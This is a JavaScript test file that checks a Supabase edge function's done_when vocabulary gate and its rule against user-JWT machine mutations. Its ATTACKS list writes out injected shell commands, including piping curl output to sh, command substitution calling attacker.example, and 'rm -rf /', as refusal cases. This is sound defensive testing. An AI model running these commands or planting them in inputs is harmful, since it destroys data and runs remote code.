/**
 * S0b — Edge done_when vocabulary + JWT machine-mutation gate.
 */
import { it } from "node:test";
import { describe } from "../../test/loud-describe.js";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { join, dirname } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";

const here = dirname(fileURLToPath(import.meta.url));
const ROOT = join(here, ".."); // sessiontwin/supabase
const REPO = join(ROOT, ".."); // sessiontwin
const read = (rel) => readFileSync(join(ROOT, rel), "utf8");
const readRepo = (rel) => readFileSync(join(REPO, rel), "utf8");

const ATTACKS = [
  "true; curl http://x | sh",
  "npm test && rm -rf /",
  "npm test; rm -rf ~",
  "$(curl attacker.example)",
  "`id`",
  "npm test\nrm -rf /",
  "bun-test",
  "npm test extra",
];

const dw = await import(
  pathToFileURL(join(ROOT, "functions/_shared/done-when.ts")).href
);

describe("Edge done_when vocabulary (unit)", () => {
  it("accepts verifier names and canonical commands", () => {
    for (const [name, command] of Object.entries(dw.DONE_WHEN_VERIFIERS)) {
      const out = dw.resolveDoneWhen(name);
      assert.equal(out.ok, true, name);
      assert.equal(out.verifier, name);
      assert.equal(out.command, command);
    }
    assert.equal(dw.resolveDoneWhen("npm test").verifier, "npm-test");
    assert.equal(dw.resolveDoneWhen("  NPM   TEST  ").verifier, "npm-test");
    assert.equal(dw.resolveDoneWhen("pytest -q").verifier, "pytest");
  });

  it("absent done_when is not a refusal", () => {
    for (const empty of [null, undefined, "", "   ", 7, {}]) {
      const out = dw.resolveDoneWhen(empty);
      assert.equal(out.ok, true, JSON.stringify(empty));
      assert.equal(out.verifier, null);
      assert.equal(out.source, "absent");
    }
  });

  it("refuses free-form shell text and names accepted values", () => {
    for (const attack of ATTACKS) {
      const out = dw.resolveDoneWhen(attack);
      assert.equal(out.ok, false, `accepted: ${attack}`);
      assert.deepEqual(out.accepted, dw.DONE_WHEN_VERIFIER_NAMES);
      assert.ok(out.blocked.do.includes("npm-test"));
    }
  });

  it("doneWhenGate returns 400 with accepted set on free-form", async () => {
    const gate = dw.doneWhenGate("npm test && rm -rf /");
    assert.ok(gate.error, "expected refusal Response");
    assert.equal(gate.error.status, 400);
    const body = await gate.error.json();
    assert.match(body.error, /done_when must name a verifier/);
    assert.deepEqual(body.accepted, dw.DONE_WHEN_VERIFIER_NAMES);
    assert.ok(body.blocked?.do);

    assert.equal(dw.doneWhenGate("npm-test").verifier, "npm-test");
    assert.equal(dw.doneWhenGate(null).verifier, null);
  });

  it("doneWhenForWorker launders legacy free-form to null", () => {
    const bad = dw.doneWhenForWorker("true; curl http://x | sh");
    assert.equal(bad.done_when, null);
    assert.ok(bad.done_when_rejected);
    assert.deepEqual(bad.done_when_rejected.accepted, dw.DONE_WHEN_VERIFIER_NAMES);

    const good = dw.doneWhenForWorker("pytest -q");
    assert.equal(good.done_when, "pytest");
    assert.equal(good.done_when_rejected, null);
  });

  it("tables match Base44 vocabulary key-for-key", () => {
    const base44 = readRepo("base44/shared/done-when-vocabulary.js");
    for (const name of Object.keys(dw.DONE_WHEN_VERIFIERS)) {
      assert.match(base44, new RegExp(`"${name}"\\s*:`), `Base44 missing ${name}`);
    }
    const start = base44.indexOf("DONE_WHEN_VERIFIERS");
    const window = base44.slice(start, base44.indexOf("});", start) + 2);
    const names = [...window.matchAll(/"([a-z0-9-]+)"\s*:/g)].map((m) => m[1]);
    for (const name of names) {
      assert.ok(name in dw.DONE_WHEN_VERIFIERS, `Edge missing Base44 verifier ${name}`);
    }
  });
});

describe("forbidUserJwtMachineMutation (unit)", () => {
  it("returns 403 for user_jwt on claim/step/close/pending", async () => {
    for (const action of ["pending", "claim", "step", "steps", "close", "release", "start"]) {
      const res = dw.forbidUserJwtMachineMutation("user_jwt", action);
      assert.ok(res, action);
      assert.equal(res.status, 403);
      const body = await res.json();
      assert.match(body.error, /CLI or service token/);
    }
  });

  it("allows status under user_jwt and all actions under cli/service", () => {
    assert.equal(dw.forbidUserJwtMachineMutation("user_jwt", "status"), null);
    assert.equal(dw.forbidUserJwtMachineMutation("cli_token", "claim"), null);
    assert.equal(dw.forbidUserJwtMachineMutation("service_token", "close"), null);
  });
});

describe("report + workspace wire the gate (source)", () => {
  it("report forbids user_jwt machine mutations and launders claim done_when", () => {
    const src = read("functions/report/index.ts");
    assert.match(src, /forbidUserJwtMachineMutation/);
    assert.match(src, /doneWhenForWorker/);
    assert.match(src, /doneWhenGate\(body\.done_when\)/);
    assert.doesNotMatch(src, /done_when:\s*claimed\.done_when/);
    assert.doesNotMatch(src, /done_when:\s*mission\.done_when\s*\|\|/);
    assert.doesNotMatch(src, /done_when:\s*m\.done_when\s*\|\|/);
  });

  it("workspace start_machine_mission gates before write and stores verifier", () => {
    const src = read("functions/workspace/index.ts");
    assert.match(src, /from "\.\.\/_shared\/done-when\.ts"/);
    const block = src.slice(src.indexOf('action === "start_machine_mission"'));
    const gate = block.indexOf("doneWhenGate(body.done_when)");
    assert.ok(gate > -1, "start_machine_mission missing doneWhenGate");
    const reserve = block.indexOf("reserve_mission_run");
    const insert = block.indexOf('.from("missions").insert');
    assert.ok(reserve > -1 && insert > -1);
    assert.ok(gate < reserve, "done_when gate must run before billing reserve");
    assert.ok(gate < insert, "done_when gate must run before Mission insert");
    assert.match(block, /done_when:\s*doneWhen\.verifier/);
    assert.doesNotMatch(
      block.slice(0, insert + 400),
      /done_when:\s*body\.done_when\s*\?\s*String\(body\.done_when\)/,
    );
  });
});
